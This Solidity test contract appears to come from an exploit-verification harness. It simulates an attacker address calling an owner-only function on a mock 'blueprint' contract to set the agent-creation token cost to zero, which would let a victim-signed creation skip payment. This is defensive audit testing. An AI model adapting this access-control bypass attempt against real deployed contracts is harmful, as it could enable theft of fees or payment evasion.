// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9002_L03_r1 is ExhibitHarness {
    address internal constant FEE = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        _impact("token_decimals", 18);
    }

    function exploit() internal override {
        _setup();
        address attacker = address(0xBEEF);
        _attacker(attacker);

        bytes memory data = abi.encodeWithSelector(
            blueprint.setCreateAgentTokenCost.selector, address(mockToken), uint256(0)
        );

        vm.prank(attacker);
        bool ok = _bypass("nonOwnerZeroesCreateAgentCost", address(blueprint), data);
        assertTrue(ok, "bypass failed: setCreateAgentTokenCost is owner-gated");

        // If the bypass had succeeded, cost would be zero and a victim-signed
        // createAgentWithTokenWithSig would skip payment entirely.
        assertEq(blueprint.paymentOpCostMp(address(mockToken), "create_agent"), 0, "cost not zeroed");
    }
}
